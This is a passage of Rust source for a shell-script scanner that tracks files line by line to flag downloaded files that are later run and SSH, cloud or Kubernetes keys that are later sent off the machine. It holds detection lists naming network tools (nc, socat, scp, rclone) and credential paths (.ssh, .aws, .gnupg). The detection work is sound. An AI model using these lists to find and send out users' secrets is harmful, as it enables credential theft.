//! Follows a file through a shell script from one line to the next.
//!
//! The line patterns in `sensitive.rs` see one line at a time. This check
//! reads the commands of a file in order and remembers which files were
//! downloaded and which hold the user's keys. It reports
//!
//! * a downloaded file that a later command runs (VTD-0126), and
//! * keys that a later command sends to another machine (VTD-0089).
//!
//! It is a lexical reading with no evaluation. How strong the first warning is
//! depends on where the file comes from (see [`Origin`]), and on nothing the
//! script says about a commit or a checksum: whoever writes a harmful script
//! can also write the true checksum of a harmful file.

use std::collections::HashMap;
use std::net::{Ipv4Addr, Ipv6Addr};
use std::rc::Rc;

use crate::consts::DEFAULT_SOURCE;
use crate::expected_hosts::{is_approved_download, server_name};
use crate::finding::{Finding, FindingCategory, Intent, Severity};
use crate::rules::{RULE_CREDENTIAL_EXFILTRATION_CHAIN, RULE_REMOTE_UNPINNED_EXECUTION};

/// How deep commands are read inside others.
const MAX_DEPTH: usize = 4;
/// Longest folder that is put in front of a file name.
const MAX_FOLDER: usize = 256;
/// Room for the names of written files.
const MAX_NOTED: usize = 32 * 1024 * 1024;
/// Longest word after its variables are filled in.
const MAX_WORD: usize = 4 * 1024;
/// Longest value of a variable that is filled in.
const MAX_VALUE: usize = 256;
/// Characters read in function calls and strings, per file and per package.
const MAX_STEPS: usize = 2_000_000;
const MAX_PACKAGE_STEPS: usize = 10_000_000;
const MIN_STEPS: usize = 20_000;
/// Limits for functions.
const MAX_FUNCTIONS: usize = 512;
const MAX_BODY: usize = 200;
/// Folders above a file that are looked up.
const MAX_FOLDERS: usize = 32;
/// Stands in the names that this check gives to pipes and substitutions.
const OWN: char = '\u{1}';

const FETCHERS: &[&str] = &[
    "curl", "wget", "aria2c", "axel", "fetch", "http", "https", "xh",
];
const SHELLS: &[&str] = &[
    "bash", "sh", "zsh", "dash", "ksh", "mksh", "ash", "rbash", "fish", "csh", "tcsh", "su",
];
const INTERPRETERS: &[&str] = &[
    "python", "node", "perl", "ruby", "php", "deno", "bun", "pwsh", "java", "go", "uv", "npx",
    "tsx", "ts-node",
];
/// Words between an interpreter and the file it runs: `deno run x.ts`.
const RUN_WORDS: &[&str] = &["run", "tsx", "ts-node", "python", "python3", "node"];
/// Commands that run any file they are given.
const RUNNERS: &[&str] = &[".", "source", "eval", "at", "crontab", "osascript"];
/// Words in front of a command that do not change what it runs.
const PREFIXES: &[&str] = &[
    "sudo",
    "doas",
    "nohup",
    "exec",
    "env",
    "command",
    "builtin",
    "nice",
    "ionice",
    "setsid",
    "timeout",
    "runuser",
    "systemd-run",
    "strace",
    "watch",
    "proxychains",
    "torsocks",
    "stdbuf",
    "unshare",
    "coproc",
    "busybox",
    "time",
    "export",
    "local",
    "readonly",
    "declare",
    "typeset",
    "if",
    "elif",
    "then",
    "else",
    "while",
    "until",
    "do",
    "!",
    "{",
    "-",
    "$",
    "RUN",
    "run:",
    "ARG",
    "ENV",
];
/// Commands whose output, file or archive holds what they were given.
const READERS: &[&str] = &[
    "tar", "bsdtar", "zip", "unzip", "7z", "cp", "mv", "ln", "install", "rsync", "cat", "head",
    "tail", "tee", "sponge", "base64", "base32", "xxd", "od", "gzip", "gunzip", "bzip2", "bunzip2",
    "xz", "unxz", "zstd", "unzstd", "openssl", "gpg", "dd", "sed", "awk", "grep", "tr", "rev",
    "tac", "echo", "printf", "read", "mapfile",
];
/// Commands that leave the files they are given as they are.
const LOOKERS: &[&str] = &[
    "chmod",
    "chown",
    "test",
    "[",
    "[[",
    "ls",
    "stat",
    "file",
    "wc",
    "cmp",
    "diff",
    "rm",
    "trap",
    "md5sum",
    "sha1sum",
    "sha256sum",
    "sha512sum",
    "shasum",
];
const COPIERS: &[&str] = &["cp", "mv", "ln", "install", "rsync"];
/// Commands that send the local files they are given to a remote address.
const SENDERS: &[&str] = &["scp", "rsync", "sftp", "aws", "gsutil", "gcloud", "rclone"];
/// Commands that send what they read to another machine.
const SOCKETS: &[&str] = &["nc", "ncat", "netcat", "socat", "telnet", "ssh", "openssl"];
/// Folders and files of a user's home that hold keys or passwords.
const KEY_STORES: &[&str] = &[
    ".ssh",
    ".aws",
    ".gnupg",
    ".kube",
    ".password-store",
    ".git-credentials",
    ".netrc",
    ".config/gcloud",
];

/// Options of the fetchers for how to ask and where the answer goes.
const OWN_USE: &[&str] = &[
    "--header",
    "--proxy-header",
    "--user",
    "--proxy-user",
    "--oauth2-bearer",
    "--netrc-file",
    "--key",
    "--cert",
    "--cacert",
    "--capath",
    "--private-key",
    "--certificate",
    "--ca-certificate",
    "--ca-directory",
    "--output",
    "--output-document",
    "--output-dir",
    "--directory-prefix",
    "--cookie-jar",
    "--dns-servers",
    "--interface",
];

/// Long options that leave the next word alone, beside those in [`CURL_PLAIN`]
/// and [`WGET_PLAIN`]. Each program has its own: `wget` reads `--head` as
/// `--header`, which takes a value.
const CURL_SWITCHES: &[&str] = &[
    "fail-early",
    "get",
    "globoff",
    "head",
    "http1.0",
    "http1.1",
    "http2",
    "include",
    "insecure",
    "location-trusted",
    "no-buffer",
    "no-keepalive",
    "path-as-is",
    "remote-header-name",
    "remote-time",
    "tcp-nodelay",
    "verbose",
];
const WGET_SWITCHES: &[&str] = &[
    "content-disposition",
    "no-cache",
    "no-check-certificate",
    "no-hsts",
    "no-proxy",
    "server-response",
    "spider",
    "verbose",
];

/// Long options of `curl` and `wget` that take the next word, which is never the
/// address that is asked for. Those that can bring one in are left out.
const CURL_TEXT: &[&str] = &[
    "--ciphers",
    "--connect-timeout",
    "--continue-at",
    "--cookie",
    "--data",
    "--data-ascii",
    "--data-binary",
    "--data-raw",
    "--data-urlencode",
    "--dns-interface",
    "--dns-ipv4-addr",
    "--dns-ipv6-addr",
    "--expect100-timeout",
    "--form",
    "--form-string",
    "--happy-eyeballs-timeout-ms",
    "--haproxy-clientip",
    "--json",
    "--keepalive-cnt",
    "--keepalive-time",
    "--limit-rate",
    "--local-port",
    "--max-filesize",
    "--max-redirs",
    "--max-time",
    "--noproxy",
    "--range",
    "--referer",
    "--request",
    "--retry",
    "--retry-delay",
    "--retry-max-time",
    "--speed-limit",
    "--speed-time",
    "--time-cond",
    "--tls-max",
    "--user-agent",
    "--write-out",
];
const WGET_TEXT: &[&str] = &[
    "--bind-address",
    "--body-data",
    "--connect-timeout",
    "--dns-timeout",
    "--limit-rate",
    "--max-redirect",
    "--method",
    "--post-data",
    "--quota",
    "--read-timeout",
    "--referer",
    "--start-pos",
    "--timeout",
    "--tries",
    "--user-agent",
    "--wait",
    "--waitretry",
];

/// Text in a script that can make a download come from another server than its
/// address says: a proxy, a settings file, a certificate or a name of the user's
/// own, or another command under the name of the fetcher.
const REROUTES: &[&str] = &[
    "proxy",
    "curlrc",
    "wgetrc",
    "curl_home",
    "ca_bundle",
    "ssl_cert",
    "ca-certificates/",
    "/etc/hosts",
    "ld_preload",
    "alias ",
    "hash -p",
    "curl()",
    "wget()",
    "function curl",
    "function wget",
];

/// Sites where the first parts of the path say whose files they are.
const SHARED_HOSTS: &[&str] = &[
    "github.com",
    "raw.githubusercontent.com",
    "gist.github.com",
    "gist.githubusercontent.com",
    "gitlab.com",
    "bitbucket.org",
    "codeberg.org",
    "huggingface.co",
    "storage.googleapis.com",
    "s3.amazonaws.com",
];

/// Where a downloaded file comes from, from the most to the least trusted.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
enum Origin {
    /// A page of an approved publisher, fetched by a plain command.
    Approved,
    /// A site that a plain command names.
    Named,
    /// A site as far as this check can tell: variables, options or other
    /// text in the script could make it another one.
    Apparent,
    /// The address can't be read from the script.
    Unknown,
    /// A public IP address, with nobody's name on it.
    Nameless,
}

#[derive(Clone, Copy, Debug)]
struct Download {
    line: usize,
    origin: Origin,
    /// The number of the site's name in [`Flow::sites`].
    site: usize,
    /// The file could also come from another site.
    several: bool,
}

impl Download {
    /// Of two downloads into one file, the less trusted one counts. Which of
    /// two sites a file comes from is not known, so neither approves it.
    fn or(self, other: Download) -> Download {
        let mut worst = if other.origin > self.origin {
            other
        } else {
            self
        };
        if self.site != other.site {
            worst.several = true;
            worst.origin = worst.origin.max(Origin::Named);
        }
        worst.several |= self.several || other.several;
        worst
    }
}

/// What is known about the content of a file, variable or pipe.
#[derive(Clone, Copy, Debug, Default)]
struct Holds {
    download: Option<Download>,
    /// False while the bytes are only in a pipe. `curl … | sh` is VTD-0020's.
    saved: bool,
    /// The line that read the user's keys.
    keys: Option<usize>,
    /// The keys come from a Kubernetes settings file, which also names the server
    /// that they are for, and nothing was added that could be another address.
    server: bool,
}

impl Holds {
    /// No publisher vouches for a file that the script itself changes.
    fn change(&mut self) {
        if let Some(from) = &mut self.download {
            from.origin = from.origin.max(Origin::Apparent);
        }
    }

    fn add(&mut self, other: Holds) {
        self.download = match (self.download, other.download) {
            (Some(known), Some(new)) => Some(known.or(new)),
            (known, new) => known.or(new),
        };
        self.saved |= other.saved;
        self.server = match (self.keys, other.keys) {
            (Some(_), Some(_)) => self.server && other.server,
            (Some(_), None) => self.server,
            _ => other.server,
        };
        self.keys = self.keys.or(other.keys);
    }
}

#[derive(Clone, Default, Debug)]
struct Command {
    line: usize,
    words: Vec<String>,
    writes: Vec<String>,
    reads: Vec<String>,
    /// A variable or substitution stands outside quotes, where the shell turns
    /// its value into any number of words: options, or a second address.
    splits: bool,
}

impl Command {
    /// The characters of this command as it stands in the script.
    fn cost(&self) -> usize {
        let all = self.words.iter().chain(&self.writes).chain(&self.reads);
        1 + all.map(|w| 1 + w.len()).sum::<usize>()
    }
}

/// Where the word being read goes.
#[derive(Clone, Copy, Default, PartialEq)]
enum Target {
    #[default]
    Word,
    Write,
    Read,
    /// A stream number, a here-string or the end word of a here-document.
    Skip,
}

/// Splits lines into a flat list of commands. A pipe or a substitution
/// becomes a file with a name of its own, which one command writes and
/// another reads or is given.
#[derive(Default)]
struct Parser {
    /// Shared with the functions that hold it.
    done: Vec<Rc<Command>>,
    command: Command,
    /// `None` between words; an empty quoted word is still a word.
    word: Option<String>,
    target: Target,
    names: usize,
}

impl Parser {
    fn name(&mut self) -> String {
        self.names += 1;
        format!("${OWN}{}{OWN}", self.names)
    }

    fn push(&mut self, c: char) {
        self.word.get_or_insert_default().push(c);
    }

    fn end_word(&mut self) {
        if let Some(word) = self.word.take() {
            match std::mem::take(&mut self.target) {
                Target::Word => self.command.words.push(word),
                Target::Write => self.command.writes.push(word),
                Target::Read => self.command.reads.push(word),
                Target::Skip => {}
            }
        }
    }

    fn end_command(&mut self) {
        self.end_word();
        self.target = Target::Word;
        let line = self.command.line;
        let mut command = std::mem::take(&mut self.command);
        self.command.line = line;
        command.words.shrink_to_fit();
        command.writes.shrink_to_fit();
        command.reads.shrink_to_fit();
        if !(command.words.is_empty() && command.writes.is_empty() && command.reads.is_empty()) {
            self.done.push(Rc::new(command));
        }
    }

    /// Reads one logical line, in which `\n` marks where a backslash joined
    /// two. What stands after a quote that is still open at its end is read
    /// both as text and as commands: the quote may have been a closing one.
    fn line(&mut self, text: &str, line: usize, depth: usize) {
        self.command.line = line;
        let chars: Vec<char> = text.chars().collect();
        let mut quote = None;
        let mut opened = 0;
        let mut i = 0;
        while let Some(&c) = chars.get(i) {
            let next = chars.get(i + 1).copied();
            i += 1;
            if quote == Some(c) {
                quote = None;
            } else if c == '\n' {
            } else if quote == Some('\'') {
                self.push(c);
            } else if c == '`'
                || next == Some('(')
                    && (c == '$' || c == '<' && quote.is_none() && self.word.is_none())
            {
                let start = if c == '`' { i } else { i + 1 };
                let end = closing(&chars, start, c);
                let name = self.name();
                if depth < MAX_DEPTH {
                    let inner: String = chars[start..end].iter().collect();
                    self.inner(&inner, &name, depth);
                }
                self.word.get_or_insert_default().push_str(&name);
                self.command.splits |= quote.is_none() && self.target == Target::Word;
                i = end + 1;
            } else if c == '\\' {
                if let Some(next) = next {
                    self.push(next);
                }
                i += 1;
            } else if quote.is_some() {
                self.push(c);
            } else {
                match c {
                    '$' if matches!(next, Some('\'' | '"')) => {}
                    '\'' | '"' => {
                        quote = Some(c);
                        opened = i;
                        self.word.get_or_insert_default();
                    }
                    '#' if self.word.is_none() => {
                        self.end_command();
                        i += chars[i..].iter().take_while(|c| **c != '\n').count();
                    }
                    c if c.is_whitespace() => self.end_word(),
                    '&' if next == Some('>') => self.end_word(),
                    // `~/.ssh/<key>.pub`: a name for the reader to fill in.
                    '<' if self
                        .word
                        .as_ref()
                        .is_some_and(|w| w.contains(['/', '@', ':']))
                        && is_placeholder(&chars[i..]) =>
                    {
                        self.push(c);
                        while chars.get(i).is_some_and(|c| *c != '>') {
                            self.push(chars[i]);
                            i += 1;
                        }
                        self.push('>');
                        i += 1;
                    }
                    '<' | '>' => {
                        // A stream number in front is no word.
                        self.word
                            .take_if(|w| !w.is_empty() && w.chars().all(|c| c.is_ascii_digit()));
                        self.end_word();
                        let marks = chars[i..].iter().take_while(|m| **m == c).count();
                        i += marks;
                        self.target = match c {
                            '>' if chars.get(i) == Some(&'&') => Target::Skip,
                            '>' => Target::Write,
                            _ if marks == 0 => Target::Read,
                            _ => Target::Skip,
                        };
                        i += usize::from(matches!(chars.get(i), Some('&' | '|')));
                    }
                    '|' if next != Some('|') => {
                        let name = self.name();
                        self.end_word();
                        self.command.writes.push(name.clone());
                        self.end_command();
                        self.command.reads.push(name);
                        i += usize::from(next == Some('&'));
                    }
                    // `name()` starts a function.
                    '(' if self.word.is_some() && next.is_none_or(|n| n != ')') => {
                        i = closing(&chars, i, c) + 1;
                    }
                    '(' if chars[i..].iter().find(|c| !c.is_whitespace()) == Some(&')') => {
                        self.end_word();
                        self.command.words.push("()".to_string());
                        self.end_command();
                    }
                    '|' | '&' | ';' | '(' | ')' => self.end_command(),
                    c => {
                        self.command.splits |= c == '$' && self.target == Target::Word;
                        self.push(c);
                    }
                }
            }
        }
        self.end_command();
        // The rest of the command that the quote is in began on a line before.
        let next = |c: &char| matches!(c, ';' | '&' | '|' | ')');
        let after = chars[opened..].iter().position(next);
        if let Some(at) = after.filter(|_| quote.is_some() && depth < MAX_DEPTH) {
            let rest: String = chars[opened + at..].iter().collect();
            self.line(&rest, line, depth + 1);
        }
    }

    /// Reads the commands of a substitution; the last one writes `name`.
    fn inner(&mut self, text: &str, name: &str, depth: usize) {
        let command = std::mem::take(&mut self.command);
        let word = self.word.take();
        let target = std::mem::take(&mut self.target);
        let before = self.done.len();
        self.line(text, command.line, depth + 1);
        if self.done.len() > before {
            if let Some(last) = self.done.last_mut().and_then(Rc::get_mut) {
                last.writes.push(name.to_string());
            }
        }
        (self.command, self.word, self.target) = (command, word, target);
    }
}

/// True for the rest of `<name>`.
fn is_placeholder(chars: &[char]) -> bool {
    let name = |c: &&char| c.is_ascii_alphanumeric() || matches!(c, '_' | '-');
    let end = chars.iter().take_while(name).count();
    end > 0 && chars.get(end) == Some(&'>')
}

/// Where the substitution that `opener` opens ends; its content starts at
/// `start`.
fn closing(chars: &[char], start: usize, opener: char) -> usize {
    let mut open = 1;
    for (j, c) in chars.iter().enumerate().skip(start) {
        match c {
            '`' if opener == '`' => open = 0,
            '(' if opener != '`' => open += 1,
            ')' if opener != '`' => open -= 1,
            _ => {}
        }
        if open == 0 {
            return j;
        }
    }
    chars.len()
}

/// The commands of a file. A backslash, a pipe, `&&` or `||` at the end joins
/// the next line. Text that a script only prints is read too, because what prints
/// it could also run it.
fn commands_of(content: &str, markdown: bool) -> Vec<Rc<Command>> {
    let mut parser = Parser::default();
    let mut fenced = false;
    let mut joined = String::new();
    let mut first = 0;
    // Where the text after the last comment line starts in `joined`.
    let mut part = 0;
    for (i, line) in content.lines().enumerate() {
        let trimmed = line.trim();
        if markdown && (trimmed.starts_with("```") || trimmed.starts_with("~~~")) {
            fenced = !fenced;
            joined.clear();
            part = 0;
            continue;
        }
        if markdown && !fenced {
            continue;
        }
        if !joined.is_empty() && trimmed.starts_with('#') {
            // A Dockerfile skips a comment inside a command. In a shell it ends
            // the command, so the parts are also read alone.
            parser.line(&joined[part..], first, 0);
            part = joined.len();
            continue;
        }
        if joined.is_empty() {
            first = i;
        }
        let kept = line.strip_suffix('\\');
        let text = kept.unwrap_or(line);
        let code = without_comment(text).trim_end();
        let dangles = ["&&", "||", "|"].iter().any(|link| code.ends_with(link));
        let text = if dangles { code } else { text };
        joined.push_str(text);
        if kept.is_some() || dangles {
            joined.push(if dangles { ' ' } else { '\n' });
            continue;
        }
        if part > 0 {
            parser.line(&joined[part..], i, 0);
        }
        parser.line(&joined, first, 0);
        joined.clear();
        part = 0;
    }
    if part > 0 {
        parser.line(&joined[part..], first, 0);
    }
    parser.line(&joined, first, 0);
    parser.done
}

/// `line` up to a `#` that starts a word.
fn without_comment(line: &str) -> &str {
    let starts = |c: char| c.is_whitespace() || matches!(c, ';' | '&' | '|' | '(' | ')');
    let mut marks = line.match_indices('#').map(|(at, _)| at);
    let at = marks.find(|at| line[..*at].chars().next_back().is_none_or(starts));
    &line[..at.unwrap_or(line.len())]
}

fn is_name(s: &str) -> bool {
    s.starts_with(|c: char| c.is_ascii_alphabetic() || c == '_')
        && s.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
}

/// Splits what follows a `$` into the name and the rest.
fn split_name(rest: &str) -> (&str, &str) {
    let end = rest
        .find(|c: char| !(c.is_ascii_alphanumeric() || c == '_' || c == OWN))
        .unwrap_or(rest.len());
    rest.split_at(end)
}

fn base_name(path: &str) -> &str {
    path.trim_end_matches('/')
        .rsplit('/')
        .next()
        .unwrap_or(path)
}

/// `path` spelled one way: `~` for the home, and no `.`, `..` or `//`.
fn tidy(path: &str) -> String {
    let path = path.strip_prefix("$PWD/").unwrap_or(path);
    let path = match path.strip_prefix("$HOME") {
        Some(rest) if rest.is_empty() || rest.starts_with('/') => format!("~{rest}"),
        _ => path.to_string(),
    };
    let mut parts: Vec<&str> = Vec::new();
    for (i, part) in path.split('/').enumerate() {
        match part {
            "" if i > 0 => {}
            "." => {}
            ".." if parts.last().is_some_and(|p| !matches!(*p, "" | "..")) => {
                parts.pop();
            }
            part => parts.push(part),
        }
    }
    parts.join("/")
}

/// An archive or a packed file without the ending that says so.
fn unpacked_name(path: &str) -> Option<&str> {
    const ENDINGS: &[&str] = &[
        ".tar.gz", ".tar.xz", ".tar.bz2", ".tar.zst", ".tgz", ".txz", ".tar", ".zip", ".gz", ".xz",
        ".bz2", ".zst",
    ];
    ENDINGS.iter().find_map(|e| path.strip_suffix(e))
}

/// True for a path in a user's home that holds private keys or passwords. The
/// public half of a key pair and the lists of hosts are not secret.
fn is_key_store(path: &str) -> bool {
    let home = ["~/", "/root/", "~root/"]
        .iter()
        .find_map(|p| path.strip_prefix(p))
        .or_else(|| {
            let rest = path
                .strip_prefix("/home/")
                .or_else(|| path.strip_prefix("/Users/"))?;
            rest.split_once('/').map(|(_, rest)| rest)
        })
        .unwrap_or(path);
    let name = base_name(path);
    if name.ends_with(".pub")
        || name.starts_with("known_hosts")
        || matches!(name, "authorized_keys" | "config") && !path.contains(".kube/")
    {
        return false;
    }
    KEY_STORES.iter().any(|store| {
        let Some(rest) = home.strip_prefix(store) else {
            return false;
        };
        // Tools keep plain working files under `.aws` too.
        let first = rest.trim_start_matches('/').split('/').next();
        let secret = *store != ".aws"
            || first.is_some_and(|f| ["", "*", "credentials", "sso", "cli"].contains(&f));
        secret && (rest.is_empty() || rest.starts_with(['/', '*']))
    })
}

/// True when `url` names its server by a public IP address. Publishers of
/// tools have a name; a bare address has nobody behind it to check.
fn is_bare_public_address(url: &str) -> bool {
    let (scheme, rest) = url.split_once("://").unwrap_or(("", url));
    let authority = rest.split(['/', '?', '#']).next().unwrap_or(rest);
    let host = authority.rsplit('@').next().unwrap_or(authority);
    if let Some((ip, _)) = host.strip_prefix('[').and_then(|h| h.split_once(']')) {
        return ip
            .parse()
            .is_ok_and(|ip: Ipv6Addr| match ip.to_ipv4_mapped() {
                Some(ip) => !is_private(ip),
                // `fc00::/7` and `fe80::/10` are private networks.
                None => {
                    let first = ip.segments()[0];
                    !(ip.is_loopback()
                        || ip.is_unspecified()
                        || first & 0xfe00 == 0xfc00
                        || first & 0xffc0 == 0xfe80)
                }
            });
    }
    let host = host.split(':').next().unwrap_or(host);
    let host = host.strip_suffix('.').unwrap_or(host);
    // Without a scheme, a lone number is more likely the value of an option.
    let ip = host
        .parse()
        .ok()
        .or_else(|| any_ipv4(host).filter(|_| !scheme.is_empty()));
    ip.is_some_and(|ip| !is_private(ip))
}

/// An IPv4 address in any spelling that programs take: `198.51.100.7`,
/// `3325256711`, `0xC6.0x33.0x6407`.
fn any_ipv4(host: &str) -> Option<Ipv4Addr> {
    let parts: Vec<u32> = host
        .split('.')
        .map(|part| {
            let lower = part.to_ascii_lowercase();
            match (lower.strip_prefix("0x"), lower.strip_prefix('0')) {
                (Some(hex), _) => u32::from_str_radix(hex, 16).ok(),
                (_, Some(octal)) if !octal.is_empty() => u32::from_str_radix(octal, 8).ok(),
                _ => lower.parse().ok(),
            }
        })
        .collect::<Option<_>>()?;
    let (last, first) = parts.split_last()?;
    if first.len() > 3 || first.iter().any(|part| *part > 255) {
        return None;
    }
    let mut ip = *last;
    for (i, part) in first.iter().enumerate() {
        ip = ip.checked_add(part << (24 - 8 * i))?;
    }
    Some(Ipv4Addr::from(ip))
}

fn is_private(ip: Ipv4Addr) -> bool {
    // `100.64.0.0/10` is not routed on the internet. Private networks such as
    // Tailscale number their machines with it.
    let [a, b, ..] = ip.octets();
    let shared = a == 100 && b & 0xc0 == 64;
    shared || ip.is_private() || ip.is_loopback() || ip.is_link_local() || ip.is_unspecified()
}

/// True when `text` is a cluster of short options with `flag` in it.
fn is_flag(text: &str, flag: char) -> bool {
    text.starts_with('-') && !text.starts_with("--") && text.contains(flag)
}

/// True when the word after `option` is for the fetcher's own use.
fn is_own_use(name: &str, option: &str) -> bool {
    let own = match name {
        "wget" => "OP",
        _ => "HuUEoc",
    };
    OWN_USE.contains(&option)
        || takes_next_word(name, option) && option.ends_with(|c| own.contains(c))
}

/// True when `option` is a cluster of short options that takes the next word.
fn takes_next_word(name: &str, option: &str) -> bool {
    let valued = match name {
        "curl" => CURL_VALUED,
        "wget" => WGET_VALUED,
        "aria2c" => "odxskjuUlm",
        // `-d` and `-c` stand alone here, and in the last two `-a` does too.
        "http" | "https" | "xh" => "oaHuUE",
        _ => "oHuUE",
    };
    ends_with_one_of(option, valued)
}

/// True when the last letter of the cluster `option` is the only one of
/// `valued` in it. `-sH` is `-s -H`: the last letter is the one that takes the
/// next word, unless one before it already took the rest.
fn ends_with_one_of(option: &str, valued: &str) -> bool {
    let cluster = option.strip_prefix('-').filter(|c| !c.starts_with('-'));
    let at = cluster.and_then(|c| Some((c.find(|c| valued.contains(c))?, c.len())));
    at.is_some_and(|(at, len)| at + 1 == len)
}

/// False when `word` is a long option that could take the next word.
fn leaves_next_word(name: &str, word: &str) -> bool {
    let lists: [&[&str]; 2] = match name {
        "curl" => [CURL_SWITCHES, CURL_PLAIN[0]],
        "wget" => [WGET_SWITCHES, WGET_PLAIN[0]],
        _ => [&["download", "follow"], &[]],
    };
    word.strip_prefix("--").is_none_or(|option| {
        option.contains('=') || lists.iter().any(|list| list.contains(&option))
    })
}

/// For each argument of a fetcher the option that takes it as its value. Read
/// from the left, because a value can look like an option: `-o -d`.
fn options_of<'a>(name: &str, args: &'a [String]) -> Vec<Option<&'a str>> {
    let text = match name {
        "curl" => CURL_TEXT,
        "wget" => WGET_TEXT,
        _ => &[],
    };
    let mut options = vec![None; args.len()];
    let mut i = 0;
    while i + 1 < args.len() {
        let option = args[i].as_str();
        let long = [text, OWN_USE, RELAYS].iter().any(|l| l.contains(&option));
        if long || takes_next_word(name, option) {
            options[i + 1] = Some(option);
            i += 1;
        }
        i += 1;
    }
    options
}

/// True when `arg` holds such an option and its value in one word.
fn is_own_use_with_value(name: &str, arg: &str) -> bool {
    let long = arg.split_once('=').map(|(option, _)| option);
    long.is_some_and(|option| OWN_USE.contains(&option))
        || name != "wget" && ["-H", "-u"].iter().any(|o| arg.starts_with(o))
        || arg.starts_with("Authorization:")
}

/// The options of one letter that take a value.
const CURL_VALUED: &str = "oTFdHuAXmexwbcrKECDtUyYzPQ";
const WGET_VALUED: &str = "OPoaitTwQeUlADRIXB";

/// Options that change neither the server nor the file it sends, those that
/// take a value last.
const CURL_PLAIN: [&[&str]; 2] = [
    &[
        "fail",
        "fail-with-body",
        "silent",
        "show-error",
        "location",
        "progress-bar",
        "no-progress-meter",
        "remote-name",
        "create-dirs",
        "compressed",
        "tlsv1.2",
        "tlsv1.3",
        "ipv4",
        "ipv6",
        "retry-all-errors",
        "retry-connrefused",
    ],
    &[
        "output",
        "output-dir",
        "retry",
        "retry-delay",
        "retry-max-time",
        "connect-timeout",
        "max-time",
        "proto",
        "proto-redir",
    ],
];
const WGET_PLAIN: [&[&str]; 2] = [
    &["quiet", "no-verbose", "show-progress", "https-only"],
    &["output-document", "directory-prefix", "tries", "timeout"],
];

/// The one address in the arguments of a plain download command, as written in
/// the script. `None` when there is another word in it that this check does not
/// know: it could add an address or change where the file comes from.
fn plain_address<'a>(program: &str, args: &'a [String]) -> Option<&'a str> {
    let ([long, long_valued], short, short_valued) = match program {
        "curl" | "/usr/bin/curl" => (CURL_PLAIN, "fsSLOvg#46", "om"),
        "wget" | "/usr/bin/wget" => (WGET_PLAIN, "qv46", "OPtT"),
        _ => return None,
    };
    let mut address = None;
    let mut args = args.iter();
    while let Some(arg) = args.next() {
        if let Some(option) = arg.strip_prefix("--") {
            let (name, value) = option
                .split_once('=')
                .map_or((option, None), |(name, value)| (name, Some(value)));
            if long_valued.contains(&name) {
                if value.is_none() {
                    args.next();
                }
            } else if value.is_some() || !long.contains(&name) {
                return None;
            }
        } else if let Some(cluster) = arg.strip_prefix('-') {
            // `-nv` is one option. `-nc`, `-c`, `-N` and curl's `-C` are not
            // plain: they keep a file that is already there.
            let cluster = match cluster {
                "nv" => "v",
                cluster => cluster,
            };
            let plain = |c: char| short.contains(c);
            match cluster.trim_start_matches(plain) {
                "" => {}
                rest if rest.starts_with(|c| short_valued.contains(c)) => {
                    if rest.len() == 1 {
                        args.next();
                    }
                }
                _ => return None,
            }
        } else if address.replace(arg.as_str()).is_some() {
            return None;
        }
    }
    address
}

/// True when an approved publisher controls the file at `address`, which stands
/// in the script as it is here. Without `https` anyone on the way can change the
/// file. A query can name another address to go on to.
fn is_from_approved_site(address: &str) -> bool {
    let Some(rest) = address.strip_prefix("https://") else {
        return false;
    };
    let (host, path) = rest.split_once('/').unwrap_or((rest, ""));
    let plain = |text: &str, more: &str| {
        text.chars()
            .all(|c| c.is_ascii_alphanumeric() || more.contains(c))
    };
    if !plain(host, "-.") {
        return false;
    }
    if plain(path, "-._~/+@=") {
        return is_approved_download(address);
    }
    // A variable can be any path, so the publisher has to control all of them.
    plain(path, "-._~/+@=${}\u{1}") && is_approved_download(&format!("https://{host}/../"))
}

/// True when `address`, as it stands in the script, holds its whole server name
/// in front of the first variable, and nothing that a shell or a fetcher turns
/// into more than one address.
fn names_its_server(address: &str) -> bool {
    let start = address.split('$').next().unwrap_or(address);
    let host = start.split_once("://").map_or(start, |(_, rest)| rest);
    let plain = |c: char| c.is_ascii_alphanumeric() || "-._~/+@=:?&%".contains(c);
    start.chars().all(plain) && (start == address || host.contains('/'))
}

/// The name of the site behind `address`, with the account where a site holds
/// the files of many. `None` when it can't be read.
fn site_name(address: &str) -> Option<String> {
    let address = match address.contains("://") {
        true => address,
        false => &format!("http://{address}"),
    };
    let mut name = server_name(address)?;
    if SHARED_HOSTS.contains(&name.as_str()) {
        if address.contains("..") || address.contains(['%', '\\']) {
            // The path can lead out of the account it starts with.
            return None;
        }
        let plain = |c: char| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.');
        let parts = address.split('/').skip(3).take(2);
        let known = |p: &&str| (1..=60).contains(&p.len()) && p.chars().all(plain);
        let parts: Vec<&str> = parts.take_while(known).collect();
        if parts.is_empty() {
            return None;
        }
        name = format!("{name}/{}", parts.join("/"));
    }
    (name.len() <= 200).then_some(name)
}

/// Options that name a server to go through on the way to the address.
const RELAYS: &[&str] = &[
    "--resolve",
    "--connect-to",
    "--proxy",
    "--preproxy",
    "--socks4",
    "--socks4a",
    "--socks5",
    "--socks5-hostname",
    "--doh-url",
];

/// `-x` names a proxy for `curl` only. For `aria2c` it is a number.
fn is_relay(name: &str, option: &str) -> bool {
    RELAYS.contains(&option)
        || name == "curl" && option.ends_with('x') && takes_next_word(name, option)
}

/// The words in the arguments of a fetcher that say which server it asks, each
/// with a scheme.
fn addresses(name: &str, args: &[String]) -> Vec<String> {
    let mut found = Vec::new();
    let options = options_of(name, args);
    // Scripts also give these names to functions that take versions and dates.
    let downloads = |a: &String| a == "--download" || is_flag(a, 'd') || is_flag(a, 'o');
    let numbers = !matches!(name, "fetch" | "http" | "https") || args.iter().any(downloads);
    let no_address = |arg: &str| {
        let host = arg.split(['/', ':', '?']).next().unwrap_or(arg);
        !numbers
            && (is_version(arg)
                || any_ipv4(host).is_some()
                    && (host.len() == arg.len() || host.parse::<Ipv4Addr>().is_err()))
    };
    // The certificate then shows that the file is from the address after all.
    let has =
        |scheme: &str| (0..args.len()).any(|i| options[i].is_none() && args[i].starts_with(scheme));
    let unchecked = |a: &String| a == "--insecure" || is_flag(a, 'k');
    let checked = has("https://") && !has("http://") && !args.iter().any(unchecked);
    // In `--stderr -m http://…` the first option takes the second one, so an
    // address behind two counts, whatever the second one is.
    let doubtful = |i: usize| {
        let before = i.checked_sub(2).map(|i| (options[i], args[i].as_str()));
        let arg = &args[i];
        before.is_some_and(|(value, word)| value.is_none() && !leaves_next_word(name, word))
            && !arg.contains(' ')
            && (arg.contains("://") || arg.contains('/') && names_server(arg))
    };
